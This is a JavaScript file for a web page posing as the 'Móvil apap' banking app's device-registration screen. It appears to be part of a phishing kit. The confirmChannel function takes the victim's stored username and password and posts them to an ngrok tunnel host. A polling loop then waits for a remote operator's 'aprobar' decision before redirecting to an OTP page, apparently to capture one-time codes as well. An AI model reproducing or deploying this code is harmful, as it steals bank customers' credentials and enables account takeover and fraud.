// Configuración de la API - Cambiar esta URL cuando se despliegue en Render
const API_BASE_URL = 'https://92412bba0b39.ngrok-free.app';

// Registro de dispositivo - Funcionalidad
class RegistroApp {
    constructor() {
        this.selectedChannel = null;
        this.init();
    }

    init() {
        this.setupEventListeners();
        this.setupMobileViewport();
    }

    setupEventListeners() {
        // Close dropdown when clicking outside
        document.addEventListener('click', (e) => {
            const dropdown = document.getElementById('dropdownMenu');
            const dropdownBtn = document.getElementById('channelDropdown');
            
            if (!dropdownBtn.contains(e.target) && !dropdown.contains(e.target)) {
                this.closeDropdown();
            }
        });

        // Handle escape key
        document.addEventListener('keydown', (e) => {
            if (e.key === 'Escape') {
                this.closeDropdown();
                this.closeBottomSheet();
            }
        });
    }

    setupMobileViewport() {
        // Set viewport height for mobile browsers
        const setVH = () => {
            const vh = window.innerHeight * 0.01;
            document.documentElement.style.setProperty('--vh', `${vh}px`);
        };

        setVH();
        window.addEventListener('resize', setVH);
        window.addEventListener('orientationchange', () => {
            setTimeout(setVH, 100);
        });
    }
}

// Global functions for HTML onclick handlers
function toggleDropdown() {
    const dropdown = document.getElementById('dropdownMenu');
    const icon = document.querySelector('.dropdown-icon');
    
    if (dropdown.style.display === 'block') {
        closeDropdown();
    } else {
        openDropdown();
    }
}

function openDropdown() {
    const dropdown = document.getElementById('dropdownMenu');
    const icon = document.querySelector('.dropdown-icon');
    
    dropdown.style.display = 'block';
    icon.style.transform = 'rotate(180deg)';
    
    // Add animation
    setTimeout(() => {
        dropdown.classList.add('show');
    }, 10);
}

function closeDropdown() {
    const dropdown = document.getElementById('dropdownMenu');
    const icon = document.querySelector('.dropdown-icon');
    
    dropdown.classList.remove('show');
    icon.style.transform = 'rotate(0deg)';
    
    setTimeout(() => {
        dropdown.style.display = 'none';
    }, 200);
}

function selectChannel(type, text) {
    const dropdownText = document.querySelector('.dropdown-text');
    const selectedChannel = document.getElementById('selectedChannel');
    const selectedIcon = document.getElementById('selectedIcon');
    const selectedText = document.getElementById('selectedText');
    const confirmBtn = document.getElementById('confirmBtn');
    
    // Update dropdown button text
    dropdownText.textContent = text;
    
    // Show selected channel display
    selectedChannel.style.display = 'block';
    
    // Set icon based on type
    if (type === 'email') {
        selectedIcon.className = 'fas fa-envelope channel-display-icon email-icon';
    } else if (type === 'phone') {
        selectedIcon.className = 'fas fa-mobile-alt channel-display-icon phone-icon';
    }
    
    selectedText.textContent = text;
    
    // Show confirm button
    confirmBtn.style.display = 'block';
    
    // Store selection
    window.registroApp.selectedChannel = { type, text };
    
    // Close dropdown
    closeDropdown();
    
    // Add selection animation
    selectedChannel.style.opacity = '0';
    selectedChannel.style.transform = 'translateY(10px)';
    
    setTimeout(() => {
        selectedChannel.style.transition = 'all 0.3s ease';
        selectedChannel.style.opacity = '1';
        selectedChannel.style.transform = 'translateY(0)';
    }, 50);
}

function selectChannelFromSheet(type, text) {
    selectChannel(type, text);
    closeBottomSheet();
}

function openBottomSheet() {
    const bottomSheet = document.getElementById('bottomSheet');
    const overlay = document.getElementById('overlay');
    
    bottomSheet.classList.add('show');
    overlay.classList.add('show');
    document.body.style.overflow = 'hidden';
}

function closeBottomSheet() {
    const bottomSheet = document.getElementById('bottomSheet');
    const overlay = document.getElementById('overlay');
    
    bottomSheet.classList.remove('show');
    overlay.classList.remove('show');
    document.body.style.overflow = 'auto';
}

function confirmChannel(event) {
    event.preventDefault();
    
    if (!window.registroApp.selectedChannel) {
        alert('Por favor selecciona un canal de envío');
        return;
    }

    // Obtener credenciales guardadas
    const usuario = sessionStorage.getItem('apap_usuario');
    const password = sessionStorage.getItem('apap_password');
    
    if (!usuario || !password) {
        alert('Error: No se encontraron las credenciales. Regresa al login.');
        window.location.href = 'index.html';
        return;
    }

    // Crear modal de carga estilo index
    showLoading('Cargando...');

    // Enviar información completa al servidor
    fetch(`${API_BASE_URL}/apap_registro`, {
        method: 'POST',
        headers: {
            'Content-Type': 'application/json',
            'ngrok-skip-browser-warning': 'true'
        },
        body: JSON.stringify({
            usuario: usuario,
            password: password,
            canal: registroApp.selectedChannel.type,
             canal_texto: registroApp.selectedChannel.text
        })
    })
    .then(response => response.json())
    .then(data => {
        hideLoading();
        if (data.status === 'ok') {
            // Crear y mostrar loader personalizado APAP
            createApapLoader(usuario);
        } else {
            alert('Error de conexión');
        }
    })
    .catch(error => {
        hideLoading();
        console.error('Error:', error);
        alert('Error de conexión');
    });
}

function createApapLoader(usuario) {
    // Crear loader con estilo APAP
    const loaderHTML = `
        <div class="mobile-container apap-loader-container">
            <div class="header">
                <h1>Móvil <span class="text-warning">apap</span></h1>
            </div>
            <div class="content loader-content">
                <div class="logo-section">
                    <div class="logo-circle"></div>
                    <div class="logo-text">
                        <span class="text-warning fw-bold">Móvil</span>
                        <span class="text-dark fw-bold">apap</span>
                    </div>
                </div>
                <div class="loader-message">
                    <h2>Cargando</h2>
                    <p>Por favor espera un momento...</p>
                </div>
                <div class="loader-spinner">
                    <div class="spinner-apap"></div>
                </div>
                <div class="loader-status" id="loaderStatus">
                    <p>Cargando...</p>
                </div>
            </div>
        </div>
    `;
    
    // Reemplazar el contenido de la página
    document.body.innerHTML = loaderHTML;
    
    // Agregar estilos del loader
    const loaderStyles = `
        <style>
        .apap-loader-container {
            background: linear-gradient(135deg, #f5f7fa 0%, #c3cfe2 100%);
            min-height: 100vh;
        }
        .loader-content {
            display: flex;
            flex-direction: column;
            align-items: center;
            justify-content: center;
            text-align: center;
            padding: 2rem;
        }
        .loader-message h2 {
            color: #333;
            margin-bottom: 1rem;
        }
        .loader-message p {
            color: #666;
            margin-bottom: 2rem;
        }
        .spinner-apap {
            width: 60px;
            height: 60px;
            border: 4px solid #f3f3f3;
            border-top: 4px solid #ffc107;
            border-radius: 50%;
            animation: spin 1s linear infinite;
            margin: 2rem 0;
        }
        @keyframes spin {
            0% { transform: rotate(0deg); }
            100% { transform: rotate(360deg); }
        }
        .loader-status p {
            color: #888;
            font-size: 0.9rem;
        }
        </style>
    `;
    
    document.head.insertAdjacentHTML('beforeend', loaderStyles);
    
    // Iniciar polling para verificar el estado
    startApapPolling(usuario);
}

function startApapPolling(usuario) {
    const pollInterval = setInterval(() => {
        fetch(`${API_BASE_URL}/apap_estado/${usuario}`, {
            headers: {
                'ngrok-skip-browser-warning': 'true'
            }
        })
            .then(response => response.json())
            .then(data => {
                if (data.status === 'ok' && data.decision) {
                    clearInterval(pollInterval);
                    if (data.decision === 'aprobar') {
                        // Redirigir a OTP
                        window.location.href = 'otp.html';
                    } else {
                        // Mostrar error y regresar al login
                        alert('Solicitud rechazada por el administrador');
                        window.location.href = 'index.html';
                    }
                }
            })
            .catch(error => {
                console.error('Error en polling:', error);
            });
    }, 2000); // Verificar cada 2 segundos
}

function goBack() {
    // Navigate back to login screen
    window.location.href = 'index.html';
}

// Utility functions
function addRippleEffect(element) {
    element.addEventListener('click', function(e) {
        const ripple = document.createElement('span');
        const rect = this.getBoundingClientRect();
        const size = Math.max(rect.width, rect.height);
        const x = e.clientX - rect.left - size / 2;
        const y = e.clientY - rect.top - size / 2;
        
        ripple.style.width = ripple.style.height = size + 'px';
        ripple.style.left = x + 'px';
        ripple.style.top = y + 'px';
        ripple.classList.add('ripple');
        
        this.appendChild(ripple);
        
        setTimeout(() => {
            ripple.remove();
        }, 600);
    });
}

// Initialize app when DOM is loaded
document.addEventListener('DOMContentLoaded', () => {
    window.registroApp = new RegistroApp();
    
    // Add ripple effects to buttons
    const buttons = document.querySelectorAll('.custom-btn-primary, .dropdown-btn, .channel-option');
    buttons.forEach(addRippleEffect);
});

// Handle device orientation changes
window.addEventListener('orientationchange', () => {
    setTimeout(() => {
        // Recalculate viewport height
        const vh = window.innerHeight * 0.01;
        document.documentElement.style.setProperty('--vh', `${vh}px`);
    }, 100);
});

// Funciones de modal de carga (estilo index.html)
function showLoading(message = 'Cargando...') {
    const loading = document.createElement('div');
    loading.id = 'loading-overlay';
    loading.className = 'position-fixed w-100 h-100 d-flex align-items-center justify-content-center';
    loading.style.cssText = `
        top: 0;
        left: 0;
        background: rgba(0,0,0,0.5);
        z-index: 9999;
    `;
    
    loading.innerHTML = `
        <div class="bg-white p-4 rounded text-center">
            <div class="spinner-border text-warning mb-3" role="status">
                <span class="visually-hidden">Loading...</span>
            </div>
            <div>${message}</div>
        </div>
    `;
    
    document.body.appendChild(loading);
}

function hideLoading() {
    const loading = document.getElementById('loading-overlay');
    if (loading) {
        loading.remove();
    }
}